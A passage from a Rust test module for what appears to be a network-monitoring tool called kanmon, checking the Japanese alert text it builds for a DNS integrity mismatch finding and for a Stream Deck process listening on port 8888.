        assert!(alert_text(&old).0.contains("暗号化 DNS の答えと合わない"));
        let new = json!({"network": {"kind": "dns_integrity"}, "dns": {"question": {"name": "github.com"}},
                         "kanmon": {"level": "warn", "score": 70,
                                    "dns": {"finding": "crosscheck_mismatch", "tls": ["203.0.113.5: 証明書の検証に失敗（x）"]}}});
        assert!(alert_text(&new).0.contains("正しい証明書を出さない"));
    }

    #[test]
    fn listen_title_has_no_arrow() {
        let v = serde_json::json!({
            "network": {"kind": "listen", "scope": "all"},
            "process": {"executable": "/Applications/Elgato Stream Deck.app/Contents/MacOS/Stream Deck"},
            "source": {"ip": "::", "port": 8888},
            "kanmon": {"level": "notice", "score": 30, "signals": []}
        });
        let (t, b) = alert_text(&v);
        assert_eq!(t, "kanmon NOTICE 30点: Stream Deck ◎ 待受 [::]:8888");
        assert!(b.contains("【通信】待受  [::]:8888"), "{b}");
    }
}
